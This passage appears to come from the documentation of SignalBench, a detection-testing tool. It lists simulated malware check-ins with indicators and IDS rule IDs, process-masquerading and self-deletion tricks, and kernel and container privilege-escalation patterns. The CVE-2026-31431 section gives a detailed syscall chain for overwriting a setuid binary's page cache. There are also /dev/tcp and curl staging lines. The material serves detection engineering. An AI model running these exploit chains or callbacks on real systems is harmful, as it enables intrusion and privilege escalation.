- The server and both clients must be 1.11.1 or later. The server refuses the run when one of the clients is older, and names it; nothing is sent

The rules named below:
- Emerging Threats (Suricata): written from HOME_NET to EXTERNAL_NET (and back, for an answer), so they fire only when the sinkhole is outside HOME_NET; a lab sinkhole on a private address usually is not
- Palo Alto Networks: a threat is named only where one was seen. On 2026-12-24 the project's reference script sent the same 18 requests, with the server's own address in the Host header, across a Palo Alto firewall, which raised four Critical threats: 13488 (Havex), 13051 (Stuxnet), 12653 (BlackEnergy) and 86758 (Volt Typhoon). It raised no malware alert on the other 14; for one of them, Dragonfly's credential lure, it raised 30520 (HTTP OPTIONS Method, Informational). The first three came again for the same requests with [the published names](#the-published-names). 86758 came again on 2026-12-25, when SignalBench sent its request with a name there instead of the address in the Host header; it is sent both ways, as another firewall may name only one of them. That day SignalBench's own check-ins went across the same firewall, and it raised for each technique the alerts named here

An endpoint sensor sees SignalBench's own process open the connections to port 80, and no child process.

### T1071-IOC-HAVEX - Suspicious Domain Connections - Havex Check-in

Description:  
The check-in of Havex ([S0093](https://attack.mitre.org/software/S0093/)), the Windows remote access trojan the Dragonfly group used against energy companies, reported in 2014.

The request, with the Host header `havex.t1071.signalbench.sigre.xyz`:

| Check-in | Request | Emerging Threats rule | Sent again as |
|----------|---------|-----------------------|---------------|
| Havex check-in | GET `/index.php?id=012345678901234567890123456789OTLABX-01-234-567890123`, nothing after the id | 2020083; the answer: 2018243, 2018244 | `www.jklgdf789dh43[.]com` |

The server is from Kaspersky, Crouching Yeti, 2014.

The sinkhole answers with Havex's reply page (`<mega http-equiv=` ... `</head><body>`, and the comment `<!--havexhavex-->`), and the result says whether it came back.

Parameters:
- `log_file`: Path to save connection log (default: /tmp/signalbench_t1071_havex.log)
- `timeout`: Seconds to wait for each connection, and for each answer; at most 6 with a Voltron victim (default: 3)

Artefacts:
- Connection log at the configured log_file path (removed at cleanup)

Detection opportunities:
- Palo Alto Networks: threat 13488, `Havex.Gen Command And Control Traffic` (Critical), as seen on 2026-12-24 with the reference script, with the published name in the Host header too ([the published names](#the-published-names))
- Emerging Threats rules 2020083 (the check-in), 2018243 and 2018244 (the reply page)
- An Internet Explorer 7 User-Agent from a Linux host, in a request with no Accept header

### T1071-IOC-STUXNET - Suspicious Domain Connections - Stuxnet Check-in

Description:  
The check-in of Stuxnet ([S0603](https://attack.mitre.org/software/S0603/)), the worm found in 2010 that changed the programs of Siemens controllers. The request is what its Windows part sent to its control servers.

The request, with the Host header `stuxnet.t1071.signalbench.sigre.xyz`:

| Check-in | Request | Emerging Threats rule | Sent again as |
|----------|---------|-----------------------|---------------|
| Stuxnet check-in | GET `/index.php?data=66a96e28` and 32 more hexadecimal digits | 2011300 | `www.mypremierfutbol[.]com`, `www.todaysfutbol[.]com` |

The servers are from Symantec, W32.Stuxnet Dossier.

Parameters:
- `log_file`: Path to save connection log (default: /tmp/signalbench_t1071_stuxnet.log)
- `timeout`: Seconds to wait for each connection, and for each answer; at most 6 with a Voltron victim (default: 3)

Artefacts:
- Connection log at the configured log_file path (removed at cleanup)

Detection opportunities:
- Palo Alto Networks: threat 13051, `Stuxnet.Gen Command and Control Traffic` (Critical), as seen on 2026-12-24 with the reference script, with either published name in the Host header too ([the published names](#the-published-names))
- Emerging Threats rule 2011300
- An Internet Explorer 7 User-Agent from a Linux host, in a request with no Accept header

### T1071-IOC-BLACKENERGY - Suspicious Domain Connections - BlackEnergy Check-ins

Description:  
Six check-ins of BlackEnergy ([S0089](https://attack.mitre.org/software/S0089/)), the Windows malware found at the Ukrainian electricity distributors after the outages of December 2015.

The six requests, in the order they are sent, with the Host header `blackenergy.t1071.signalbench.sigre.xyz`:

| Check-in | Request | Emerging Threats rule | Sent again as |
|----------|---------|-----------------------|---------------|
| BlackEnergy check-in | POST `/getcfg.php`, form body `id=OTLAB_TEST&bid=otlab01&t=1` | 2019283 | `46.165.222[.]28` |
| BlackEnergy 2 encrypted | POST `/getcfg.php`, form body `otlab=` and 64 hexadecimal digits | 2010885 | `46.165.222[.]28` |
| BlackEnergy 2 plugin | POST `/getcfg.php`, form body `getp=otlab&id=xOTLAB_01234567&ln=en&bid=1&nt=2600&cn=otlab` | 2010886 | `46.165.222[.]28` |
| BlackEnergy 2 check-in | POST `/otlab.php`, form body `id=OTLAB&bid=1&dv=1&dpv=1` | 2019281 | `46.165.222[.]28` |
| BlackEnergy configuration | GET `/dirconf/check.php` | 2019412, which matches only a numeric Host: raised with the published address, not with our name | `95.143.193[.]131` |
| BlackEnergy bot | POST `/otlab/stat.php`, form body `id=xOTLAB_01234567&build_id=1`, `Cache-Control: no-cache` | 2007668; also 2018078, written for another bot, Kbot | `psamtek[.]cn` |

The servers are from Kaspersky, BE2 custom plugins, 2014 (the first four), ESET, Black Hat 2022 (the configuration's) and Arbor, BlackEnergy DDoS bot, 2007 (the bot's).

Parameters:
- `log_file`: Path to save connection log (default: /tmp/signalbench_t1071_blackenergy.log)
- `timeout`: Seconds to wait for each connection, and for each answer; at most 6 with a Voltron victim (default: 3)

Artefacts:
- Connection log at the configured log_file path (removed at cleanup)

Detection opportunities:
- Palo Alto Networks: threat 12653, `Bot: BlackEnergy Command and Control` (Critical), as seen on 2026-12-24 when the reference script sent the bot's request, with the published name in the Host header too ([the published names](#the-published-names))
- Palo Alto Networks: threat 14984, `Suspicious HTTP Evasion Found` (Informational), for the other five requests with their published addresses, as seen on 2026-12-24 with the reference script
- Emerging Threats rules 2019283, 2010885, 2010886, 2019281, 2019412 and 2007668, one for each request. 2019412, the configuration request's, matches only a numeric Host: it is raised by the one with the published address there, not by the one with SignalBench's own name. The bot's request also raises 2018078, written for another bot, Kbot: that is no mistake
- An Internet Explorer 7 User-Agent from a Linux host, in requests with no Accept header

### T1071-IOC-TELEBOTS - Suspicious Domain Connections - TeleBots Check-ins

Description:  
Three check-ins of the Windows tools of TeleBots, the BlackEnergy group's successors ([G0034](https://attack.mitre.org/groups/G0034/)), reported in 2016 at Ukrainian financial companies.

The three requests, in the order they are sent, with the Host header `telebots.t1071.signalbench.sigre.xyz`:

| Check-in | Request | Emerging Threats rule | Sent again as |
|----------|---------|-----------------------|---------------|
| TeleBots check-in 1 | POST `/Hello` (a URI of six characters), form body `varname=otlab-test` | 2023654 | `93.190.137[.]212` |
| TeleBots check-in 2 | POST `/` (a URI of one character), no Content-Type, body `value=otlab-test` | 2023652 | `95.141.37[.]3` |
| TeleBots user agent | POST `/otlab`, User-Agent exactly `Mozilla/5.0;`, no Content-Type | 2023653 | `80.233.134[.]147` |

The servers are from ESET, TeleBots, 2016.

Parameters:
- `log_file`: Path to save connection log (default: /tmp/signalbench_t1071_telebots.log)
- `timeout`: Seconds to wait for each connection, and for each answer; at most 6 with a Voltron victim (default: 3)

Artefacts:
- Connection log at the configured log_file path (removed at cleanup)

Detection opportunities:
- Emerging Threats rules 2023654, 2023652 and 2023653, one for each request
- Palo Alto Networks: threat 14984, `Suspicious HTTP Evasion Found` (Informational), for each request with its published address, as seen on 2026-12-24 with the reference script ([the published names](#the-published-names))
- A User-Agent of exactly `Mozilla/5.0;`, an Internet Explorer 7 one from a Linux host, and requests with no Accept header

### T1071-IOC-DRAGONFLY - Suspicious Domain Connections - Dragonfly Check-ins

Description:  
Three requests of the Dragonfly group ([G0035](https://attack.mitre.org/groups/G0035/)), which goes after energy companies: the check-ins of its malware Karagany ([S0094](https://attack.mitre.org/software/S0094/)) and Goodor, and its credential lure, a planted link to a picture that makes Windows ask the attacker's server for it and is after the user's password hash. The group's Havex is T1071-IOC-HAVEX.

The three requests, in the order they are sent, with the Host header `dragonfly.t1071.signalbench.sigre.xyz`:

| Check-in | Request | Emerging Threats rule | Sent again as |
|----------|---------|-----------------------|---------------|
| Karagany check-in | POST `/check_value.php`, form body `identifiant=otlab&version=1` | 2018443; the answer: 2018629 | `93.171.216[.]118` |
| Goodor check-in | GET `/otlab.aspx?abc=<32 hexadecimal digits>&def=otlab&ghi=<the same 32>`, User-Agent `Go-http-client/1.1` | 2024894 | `176.53.11[.]130` |
| Dragonfly credential lure | OPTIONS `/ame_icon.png`, no User-Agent | 2024899 | `184.154.150[.]66` |

The servers are from Talos, LightsOut, 2014 (Karagany's), One Night in Norfolk, 2020 (Goodor's) and CISA, March 2018 (the credential lure's).

The sinkhole answers Karagany's check-in with an order to download and run a file, `work:1|downexec` and a URL whose name cannot exist (`ot-lab.invalid`). SignalBench does not follow it; the result says whether it came back.

Parameters:
- `log_file`: Path to save connection log (default: /tmp/signalbench_t1071_dragonfly.log)
- `timeout`: Seconds to wait for each connection, and for each answer; at most 6 with a Voltron victim (default: 3)

Artefacts:
- Connection log at the configured log_file path (removed at cleanup)

Detection opportunities:
- Palo Alto Networks: threat 30520, `HTTP OPTIONS Method` (Informational), as seen on 2026-12-24 when the reference script sent the credential lure's request
- Palo Alto Networks: for the published addresses threat 14984, `Suspicious HTTP Evasion Found` (Informational), and for the credential lure's the URL category `malware`, as seen on 2026-12-24 with the reference script ([the published names](#the-published-names))
- Emerging Threats rules 2018443 (Karagany), 2018629 (the order in the answer), 2024894 (Goodor) and 2024899 (the credential lure)
- An HTTP OPTIONS request for a picture, and an Internet Explorer 7 User-Agent from a Linux host

### T1071-IOC-VPNFILTER - Suspicious Domain Connections - VPNFilter Check-in

Description:  
A request of VPNFilter ([S1010](https://attack.mitre.org/software/S1010/)), the malware of 2018 for small routers and network storage. One of its modules watched Modbus traffic.

The request, with the Host header `vpnfilter.t1071.signalbench.sigre.xyz`:

| Check-in | Request | Emerging Threats rule | Sent again as |
|----------|---------|-----------------------|---------------|
| VPNFilter check-in | GET `/otlab`, `Accept: */*`, User-Agent exactly `curl53` | 2026429 | `103.6.146[.]194`, `toknowall[.]com` |

The servers are from Talos, 2018; the name was seized by the FBI.

Parameters:
- `log_file`: Path to save connection log (default: /tmp/signalbench_t1071_vpnfilter.log)
- `timeout`: Seconds to wait for each connection, and for each answer; at most 6 with a Voltron victim (default: 3)

Artefacts:
- Connection log at the configured log_file path (removed at cleanup)

Detection opportunities:
- Emerging Threats rule 2026429
- Palo Alto Networks: the URL category `malware` for the published name, and threat 14984, `Suspicious HTTP Evasion Found` (Informational), for the published address, as seen on 2026-12-24 with the reference script ([the published names](#the-published-names))
- A User-Agent of exactly `curl53`

### T1071-IOC-VOLTTYPHOON - Suspicious Domain Connections - Volt Typhoon Check-ins

Description:  
A request with the User-Agent published for Volt Typhoon ([G1017](https://attack.mitre.org/groups/G1017/)), the group found in the networks of critical infrastructure in the United States, reported in 2023.

The request goes twice, the same but for the Host header, because a firewall may name only one of the two:

| Check-in | Request | Host header | Emerging Threats rule |
|----------|---------|-------------|-----------------------|
| Volt Typhoon user agent | GET `/otlab`, User-Agent `Mozilla/5.0 (Windows NT 6.1; WOW64; rv:68.0)`, three tabs, four spaces, `Gecko/20100101 Firefox/68.0` | `volttyphoon.t1071.signalbench.sigre.xyz` | 2048899 |
| Volt Typhoon user agent, address in Host | the same | the address it is sent to: the sinkhole's, or the victim's under Voltron | 2048899 |

The sinkhole answers the second with the page it has for its bare address, nginx's welcome page. Neither is sent with a published name, and no check request goes out: the report on this User-Agent names no server.

Parameters:
- `log_file`: Path to save connection log (default: /tmp/signalbench_t1071_volttyphoon.log)
- `timeout`: Seconds to wait for each connection, and for each answer; at most 6 with a Voltron victim (default: 3)

Artefacts:
- Connection log at the configured log_file path (removed at cleanup)

Detection opportunities:
- Palo Alto Networks: threat 86758, `Generic Malicious User-Agent Detection` (Critical), as seen on 2026-12-24 with the reference script and the server's address in the Host header, as the second request has it, and on 2026-12-25 when SignalBench sent it with a name there, as the first has it
- Emerging Threats rule 2048899
- Tab characters in a User-Agent

### T1071-IOC-KAPEKA - Suspicious Domain Connections - Kapeka Check-in

Description:  
A request for the orders of Kapeka ([S1190](https://attack.mitre.org/software/S1190/)), a Windows backdoor used in Eastern Europe since 2022 and tied to the Sandworm group.

The request, with the Host header `kapeka.t1071.signalbench.sigre.xyz`:

| Check-in | Request | Emerging Threats rule | Sent again as |
|----------|---------|-----------------------|---------------|
| Kapeka check-in | GET `/kapeka`, no User-Agent | none; the answer: 2052172 to 2052179 | `88.80.148[.]65` |

The server is from WithSecure, 2024.

The request has nothing of Kapeka's in it. The sinkhole answers with a JSON page of its eight orders (run a command, read or write a file, launch a process, remove itself ...), which is what the rules look for. SignalBench follows none of them; the result says whether the page came back.

Parameters:
- `log_file`: Path to save connection log (default: /tmp/signalbench_t1071_kapeka.log)
- `timeout`: Seconds to wait for each connection, and for each answer; at most 6 with a Voltron victim (default: 3)

Artefacts:
- Connection log at the configured log_file path (removed at cleanup)

Detection opportunities:
- Emerging Threats rules 2052172 to 2052179, one for each order in the answer
- Palo Alto Networks: for the published address the URL category `malware` and threat 14984, `Suspicious HTTP Evasion Found` (Informational), as seen on 2026-12-24 with the reference script ([the published names](#the-published-names))

### T1071-IOC-HADES - Suspicious Domain Connections - Hades Check-in

Description:  
The request of a downloader of Hades, the group behind Olympic Destroyer ([S0365](https://attack.mitre.org/software/S0365/)), the malware of the Winter Olympics of 2018. This is an attack on ordinary IT, not on industrial systems.

The request, with the Host header `hades.t1071.signalbench.sigre.xyz`:

| Check-in | Request | Emerging Threats rule | Sent again as |
|----------|---------|-----------------------|---------------|
| Hades downloader | GET `/check/index`, `Connection: Keep-Alive`, no User-Agent | 2026619 | `findupdatems[.]com` |

The server is from Check Point, 2018.

Parameters:
- `log_file`: Path to save connection log (default: /tmp/signalbench_t1071_hades.log)
- `timeout`: Seconds to wait for each connection, and for each answer; at most 6 with a Voltron victim (default: 3)

Artefacts:
- Connection log at the configured log_file path (removed at cleanup)

Detection opportunities:
- Emerging Threats rule 2026619
- An HTTP request with no User-Agent

## DEFENSE EVASION - Process Manipulation

### T1036-PROC - Process Name Masquerading

Description:  
Changes process name at runtime using prctl(PR_SET_NAME) to mimic legitimate system processes like [kworker], [migration], sshd, or systemd. Each spawned masqueraded child performs activity that a real kernel worker or system daemon would not - writing to a user-path stage file and opening a TCP socket - so the detection signal goes beyond a spoofed ps row.

How it works:
1. Records original process name from /proc/self/comm
2. Uses prctl(PR_SET_NAME) to change the main process name
3. Writes directly to /proc/self/comm as an alternative method
4. Spawns a bash helper script that renames itself, then forks four subshell children renamed to `kworker`, `apache2`, `sshd`, and `crond`. Each child writes a stage file, `signalbench_masq_<name>` in the run's private directory, and attempts a TCP connect to the sinkhole via bash `/dev/tcp/<sinkhole>/80`. A real `[kworker]` thread does not open user-space sockets or write to user paths - this is the strong behavioural signal.
5. Restores the original process name after demonstration
6. Generates telemetry for process monitoring detection

Parameters:
- `log_file`: Path to save masquerading log
- `target_name`: Process name to masquerade as (default: [kworker/0:1])

Artefacts:
- Masquerading log file (cleaned up automatically)
- The run's private directory with the helper script `signalbench_masq_child.sh` and the stage files `signalbench_masq_{kworker,apache2,sshd,crond}` (cleaned up automatically)

Detection opportunities:
- prctl syscalls with PR_SET_NAME
- Writes to /proc/self/comm
- Mismatched process names vs executable paths
- Kernel thread names from userspace processes
- Comm field changes in process accounting
- Processes appearing as `[kworker]`, `sshd`, or `crond` writing to user paths or opening outbound TCP sockets (kernel workers never do this)

### T1070.004-SELF - Self-Deleting Binary Pattern

**Attribution:** Based on ttp-bench evasion techniques

Description:  
Demonstrates the self-deleting binary evasion technique where a running process unlinks its own executable from disk, leaving only the in-memory image. This is a common malware technique to evade forensic analysis.

How it works:
1. Creates test shell script that deletes itself while running
2. Monitors /proc/self/exe for "(deleted)" indicator
3. Compiles C program that calls unlink() on argv[0]
4. Demonstrates continued execution after self-deletion
5. Records process state before and after deletion
6. Generates telemetry for forensic detection

Parameters:
- `log_file`: Path to save execution log
- `work_dir`: Working directory for test binaries

Artefacts:
- Test binaries and scripts (cleaned up automatically)
- Marker files showing deletion status (cleaned up automatically)

Detection opportunities:
- unlink syscalls on /proc/self/exe paths
- Processes with "(deleted)" in exe link
- File deletions immediately after execution
- Missing executable files for running processes
- Process execution from memory without disk backing

---

## PRIVILEGE ESCALATION - Kernel CVE Exploits

### T1068.001 - CVE-2024-1086 Nftables Exploit

Description:
Executes the CVE-2024-1086 nftables exploit pattern, targeting a double-free vulnerability in the Linux kernel netfilter subsystem. Creates user namespaces and manipulates nftables rules with specific verdict patterns.

How it works:
1. Creates user namespace via unshare --user (if available)
2. Creates the nftables table `table_name`. One that is already there and does not start with `signalbench` is refused
3. Creates chain with base hook configuration
4. Adds rules with verdict patterns (accept, drop, reject, queue), all matching only the source address 192.0.2.1 (TEST-NET-1), so no traffic of the host is ever affected
5. Performs rapid rule creation/deletion cycles to trigger memory patterns
6. Executes fork operations mimicking exploit behaviour
7. Writes a recognisable PoC artefact at `/tmp/signalbench_cve-2024-1086-poc-<pid>.c` containing a fragment with the CVE ID, characteristic kernel API references (`nft_setelem_catchall`, `nf_tables`), and a published-reference comment. Holds the file for 2 seconds so file-content scanners can register it, then removes it (or retains it under `--no-cleanup`).
8. Complete cleanup removes all nftables rules and tables

Commands executed:
```bash
unshare --user --map-root-user echo "Namespace created successfully"
nft add table ip signalbench_test
nft add chain ip signalbench_test test_chain { type filter hook input priority 0 \; }
nft add rule ip signalbench_test test_chain ip saddr 192.0.2.1 counter accept
nft delete table ip signalbench_test
```

Parameters:
- `table_name`: Name for the nftables test table (default: `signalbench_test`)
- `chain_name`: Name for the nftables test chain (default: `test_chain`)
- `namespace_attempts`: Number of user namespace creation attempts (default: `3`)

Verification phase:
- Uses shared `verify_command` helper to run `/bin/sh -c "id -u"` after the exploit chain completes. The shell wrap places the verification under a sh -> id process tree rather than signalbench -> id, matching the post-exploitation lineage real tooling produces.
- Logs `[CVE-2024-1086] [VERIFIED] id ok: 0` when privilege escalation is achieved
- If SignalBench was not root to begin with, a success also logs `[CVE-2024-1086] [CRITICAL] Privilege escalation VERIFIED: id ok: 0`; as root the line reads `[VERIFIED] id ok: 0 (was already root -- no escalation)` instead
- Logs `[CVE-2024-1086] [UNVERIFIED] <reason>` on a patched kernel (expected outcome)
- Verification is always attempted; force mode does not skip it

Detection opportunities:
- User namespace creation (unshare syscalls)
- Rapid nftables rule manipulation
- Netfilter verdict pattern sequences
- Process forking patterns during rule manipulation
- nft command execution with specific table names
- A `/bin/sh -c "id -u"` invocation immediately after the exploit chain (post-exploit EUID check under a shell parent)
- File write to `/tmp/signalbench_cve-2024-1086-poc-*.c` containing CVE-keyed PoC content (file reputation and AV file scanners)

### T1068.002 - CVE-2025-38352 POSIX CPU Timer Race

Description:
Executes the CVE-2025-38352 POSIX CPU timer race condition exploit pattern. Creates CPU timers, forks child processes, and attempts timer deletion race conditions targeting use-after-free behaviour.

How it works:
1. Creates and compiles C program using timer_create syscall
2. Spawns configurable number of child processes
3. Each child creates CLOCK_PROCESS_CPUTIME_ID timer
4. Attempts timer deletion race via rapid timer_delete calls
5. Uses ptrace operations for process tracing (optional)
6. Simulates signalfd for timer signal handling
7. Writes a recognisable PoC artefact at `/tmp/signalbench_cve-2025-38352-poc-<pid>.c` containing a fragment with the CVE ID, the affected kernel path (`kernel/time/posix-cpu-timers.c`), and characteristic API references (`timer_create`, `SIGEV_THREAD_ID`, `tgkill`). Holds the file for 2 seconds, then removes it (or retains under `--no-cleanup`).
8. Cleanup removes the run's files. It signals no recorded PID (one could be another process's by then): the program's children end with it

Commands executed:
```bash
gcc -o timer_race timer_race.c -lrt
./timer_race
strace -e timer_create,timer_delete,fork ./timer_race
```

Parameters:
- `race_attempts`: Number of race condition attempts (default: `5`)
- `child_processes`: Number of child processes to fork (default: `4`)
- `use_ptrace`: Enable ptrace operations (default: true)

Verification phase:
- Uses shared `verify_command` helper to run `/bin/sh -c "id -u"` after the exploit chain completes. The shell wrap places the verification under a sh -> id process tree rather than signalbench -> id.
- Logs `[CVE-2025-38352] [VERIFIED] id ok: 0` when privilege escalation is achieved
- If SignalBench was not root to begin with, a success also logs `[CVE-2025-38352] [CRITICAL] Privilege escalation VERIFIED: id ok: 0`; as root the line reads `[VERIFIED] id ok: 0 (was already root -- no escalation)` instead
- Logs `[CVE-2025-38352] [UNVERIFIED] <reason>` on a patched kernel (expected outcome)
- Verification is always attempted; force mode does not skip it

Detection opportunities:
- timer_create/timer_delete syscalls
- Rapid process forking patterns
- ptrace attachments to child processes
- signalfd creation for timer signals
- C compilation followed by immediate execution
- A `/bin/sh -c "id -u"` invocation immediately after the exploit chain (post-exploit EUID check under a shell parent)
- File write to `/tmp/signalbench_cve-2025-38352-poc-*.c` containing CVE-keyed PoC content

### T1068.003 - CVE-2025-40190 Ext4 Xattr Underflow

Description:
Executes the CVE-2025-40190 ext4 extended attribute underflow exploit pattern. Manipulates extended attributes on test files to trigger refcount underflow conditions in the ext4 filesystem.

How it works:
1. Creates test files in the run's private directory, `/tmp/signalbench_xattr_<session>_<random>/` (0700)
2. Sets extended attributes using setfattr with specific patterns
3. Performs rapid xattr set/get cycles to manipulate refcounts
4. Uses getfattr to read back and verify attribute states
5. Attempts attribute deletion and recreation sequences
6. Writes a recognisable PoC artefact at `/tmp/signalbench_cve-2025-40190-poc-<pid>.c` containing a fragment with the CVE ID, the affected kernel path (`fs/ext4/xattr.c`), and the characteristic `EXT4_XATTR_PAD` underflow trigger constants. Holds the file for 2 seconds, then removes it (or retains under `--no-cleanup`).
7. Complete cleanup removes all test files and attributes

Commands executed:
```bash
setfattr -n user.signalbench.test -v "exploit_pattern_data" /tmp/signalbench_xattr_.../xattr_test_0.dat
setfattr -n trusted.overlay.opaque -v "y" /tmp/signalbench_xattr_.../xattr_test_0.dat
getfattr -n user.signalbench.test /tmp/signalbench_xattr_.../xattr_test_0.dat
setfattr -x user.signalbench.test /tmp/signalbench_xattr_.../xattr_test_0.dat
```

Parameters:
- `num_files`: Number of test files to create (default: `5`)
- `xattr_iterations`: Number of xattr manipulation cycles (default: 10)
- `xattr_size`: Size of xattr value in bytes (default: `256`)

Verification phase:
- Uses shared `verify_command` helper to run `/bin/sh -c "id -u"` after the exploit chain completes. The shell wrap places the verification under a sh -> id process tree rather than signalbench -> id.
- Logs `[CVE-2025-40190] [VERIFIED] id ok: 0` when privilege escalation is achieved
- If SignalBench was not root to begin with, a success also logs `[CVE-2025-40190] [CRITICAL] Privilege escalation VERIFIED: id ok: 0`; as root the line reads `[VERIFIED] id ok: 0 (was already root -- no escalation)` instead
- Logs `[CVE-2025-40190] [UNVERIFIED] <reason>` on a patched kernel (expected outcome)
- Verification is always attempted; force mode does not skip it

Detection opportunities:
- setfattr/getfattr command execution
- Extended attribute syscalls (setxattr, getxattr, removexattr)
- Rapid filesystem metadata operations
- Trusted namespace xattr manipulation
- File operations in temporary directories
- A `/bin/sh -c "id -u"` invocation immediately after the exploit chain (post-exploit EUID check under a shell parent)
- File write to `/tmp/signalbench_cve-2025-40190-poc-*.c` containing CVE-keyed PoC content

### T1068.004 - CVE-2026-31431 Copy Fail

Description:
Executes the CVE-2026-31431 AF_ALG + splice + recv syscall chain against a private setuid copy of
/usr/bin/su (Phase 1; root-owned, in a 0700 directory, removed at cleanup -- never the real one,
whose cached pages a vulnerable kernel would change for everyone), then writes the original copy.fail/exp proof-of-concept script to /tmp as a non-executed file
artefact and deletes it (Phase 2). The two phases are complementary detection surfaces and both
run from a single `signalbench run T1068.004` invocation.

A logic flaw in algif_aead.c causes page-cache pages delivered via splice() to land in the
writable AEAD destination scatterlist; the authencesn scratch write overwrites 4 controlled bytes
in the kernel's cached copy of the target file without touching on-disk data.

Safety contract: counter-pattern payload only (no shellcode), no execve, posix_fadvise(DONTNEED)
eviction after every chunk. The Phase 2 file is never executed.

How it works:

Phase 1 - AF_ALG syscall chain (37-chunk loop):

1. Target file preparation:
   - copy /usr/bin/su into a private 0700 directory, setuid root (as root; `target_file` names a file instead)
   - open(the copy, O_RDONLY) and fstat to confirm SUID flag
   - read(first 4096 bytes) to warm the page cache

2. Per-chunk loop (37 iterations x 4 bytes = 148-byte counter-pattern payload):
   For each 4-byte chunk, a fresh AF_ALG socket is created and the full chain runs:
   - socket(AF_ALG, SOCK_SEQPACKET, 0)
   - bind() with authencesn(hmac(sha256),cbc(aes)) AEAD algorithm
   - setsockopt(SOL_ALG, ALG_SET_KEY) with COPY_FAIL_KEY: 40-byte
     crypto_authenc_key_param netlink attribute header
     (08 00 01 00 00 00 00 10 = nla_len=8, nla_type=1, enckeylen=16)
     followed by 32 null bytes (16-byte HMAC auth key || 16-byte AES enc key)
   - setsockopt(SOL_ALG, ALG_SET_AEAD_AUTHSIZE, NULL, 4)
   - accept() to obtain the transform fd
   - sendmsg(tfm_fd, MSG_MORE) with iov=[0x41 x 4 || chunk[0..4]] and control messages:
       ALG_SET_OP = ALG_OP_DECRYPT
       ALG_SET_IV = 16-byte null IV
       ALG_SET_AEAD_AUTHSIZE = 4
     Note: sendmsg is called BEFORE the splice pair -- the exact ordering the real exploit uses
   - pipe2(O_CLOEXEC)
   - splice(file_fd, offset_src=chunk_offset, pipe_w, len=chunk_offset+4)
   - splice(pipe_r, tfm_fd, len=chunk_offset+4)
   - recv(tfm_fd, buf, 8 + chunk_offset) -> EBADMSG/EINVAL expected
   - posix_fadvise(file_fd, 0, 0, POSIX_FADV_DONTNEED) to evict the page-cache entry
   - All file descriptors for this chunk closed

Phase 2 - PoC file artefact:

1. Decrypts the copy.fail/exp script bytes in memory (XOR with fixed key; stored encrypted
   in the binary to avoid binary-level scanning)
2. Writes the decrypted bytes to /tmp/signalbench_copyfail_<pid>.py
3. Waits 2 seconds to allow file-scanning to complete
4. Deletes the file
5. The file is never executed

Phase 3 - Behavioural tail (curl->su lineage + PAM auth failure):

1. Runs curl against the sinkhole IP with --resolve and --noproxy flags so the TCP session is
   pinned to the sinkhole while the Host header and request path carry copy.fail/exp indicators
   on the wire (Host: copy.fail, GET /exp). Inline HTTP proxies and URL-filtering appliances
   observe a copy.fail/exp staging request without the binary contacting the real domain.
2. Immediately after curl exits, spawns `setsid su root -c id`. setsid detaches the child from
   the controlling tty so su fails authentication immediately without prompting. On patched hosts
   the exit code is non-zero and a PAM auth-failure entry appears in /var/log/auth.log; on
   unpatched sudo the id output fires a [CRITICAL] log line.
3. The correlated curl->su lineage within one short window is the high-value detection IOC: a
   curl process whose command line references copy.fail/exp staging, followed by an su process
   with setsid as parent, followed by a PAM authentication-failure syslog entry.
4. Phase 3 fires regardless of whether the Phase 1 AF_ALG syscall chain produced a kernel
   EBADMSG (patched kernel) or a partial cache write (unpatched kernel). On patched hosts where
   Phase 1 generates less telemetry, Phase 2 and Phase 3 still deliver their detection signals.

Syscalls generated (one representative chunk iteration; 37 iterations run in total):
```
socket(AF_ALG, SOCK_SEQPACKET, 0)
bind(alg_fd, {salg_type="aead", salg_name="authencesn(hmac(sha256),cbc(aes))"})
setsockopt(alg_fd, SOL_ALG, ALG_SET_KEY, copy_fail_key, 40)
setsockopt(alg_fd, SOL_ALG, ALG_SET_AEAD_AUTHSIZE, NULL, 4)
accept(alg_fd, NULL, NULL) -> tfm_fd
open("<private setuid copy of su>", O_RDONLY) -> file_fd
fstat(file_fd, ...)
read(file_fd, buf, 4096)
sendmsg(tfm_fd, {iov=[0x41*4 || chunk], cmsg=[ALG_SET_OP, ALG_SET_IV, ALG_SET_AEAD_AUTHSIZE]}, MSG_MORE)
pipe2([pipe_r, pipe_w], O_CLOEXEC)
splice(file_fd, &offset=chunk_offset, pipe_w, NULL, chunk_offset+4, 0)
splice(pipe_r, NULL, tfm_fd, NULL, chunk_offset+4, 0)
recv(tfm_fd, buf, 8+chunk_offset, 0)  -> EBADMSG/EINVAL
posix_fadvise(file_fd, 0, 0, POSIX_FADV_DONTNEED)
openat(AT_FDCWD, "/tmp/signalbench_copyfail_<pid>.py", O_WRONLY|O_CREAT)  [Phase 2]
unlinkat(AT_FDCWD, "/tmp/signalbench_copyfail_<pid>.py")                    [Phase 2]
```

Parameters:
- `target_file`: Target setuid binary for the page-cache write (no default: a private copy of /usr/bin/su is made). Naming a file, such as /usr/bin/su, targets that file itself: an explicit opt-in, since on a vulnerable kernel its cached pages are written

Detection opportunities:
- Phase 1 syscall signals:
  - socket(AF_ALG, SOCK_SEQPACKET) syscall repeated ~37 times in a tight loop -- rare outside
    kernel crypto test suites
  - bind() with authencesn AEAD algorithm name string
  - setsockopt(SOL_ALG, ALG_SET_KEY) with a 40-byte netlink-attribute-encoded key
  - sendmsg() with MSG_MORE and ALG_SET_IV/ALG_SET_OP control messages called BEFORE splice()
  - splice() from a setuid binary into an AF_ALG transform fd
  - posix_fadvise(POSIX_FADV_DONTNEED) on a setuid binary immediately after splice activity,
    repeated per iteration -- high-confidence page-cache eviction pattern
  - Combination of AF_ALG socket + splice-from-setuid-binary is a strong exploitation indicator
- Phase 2 file signals:
  - Creation of /tmp/signalbench_copyfail_<pid>.py -- file reputation or content-hash match
    against the copy.fail/exp PoC script
  - File is written and deleted without being executed; write event alone is the detection signal
- Phase 3 behavioural signals:
  - curl process with command line referencing copy.fail/exp and staging a file to /tmp; the
    actual TCP session targets the sinkhole IP but Host: copy.fail travels on the wire
  - su process launched via setsid within the SignalBench process tree; the setsid parent is
    the distinguishing anomaly (a legitimate root escalation does not route through setsid)
  - PAM authentication-failure entry in /var/log/auth.log for su
  - Correlated curl->setsid->su lineage within a single short window is the high-confidence
    composite indicator

---

## PRIVILEGE ESCALATION - Container Escape: RunC CVE Exploits

### T1611.012 - RunC Masked Path Escape

Description:
Executes the CVE-2025-31133 runC masked path escape pattern. Attempts to bypass container isolation by creating symlinks to masked paths and attempting bind mount operations.

How it works:
1. Detects container environment and runtime
2. Creates symlinks from /dev/null to target paths:
   - /proc/sys/kernel/core_pattern
   - /proc/sysrq-trigger
   - /proc/sys/kernel/modprobe
3. Attempts bind mount operations to expose masked paths, in a mount namespace of their own
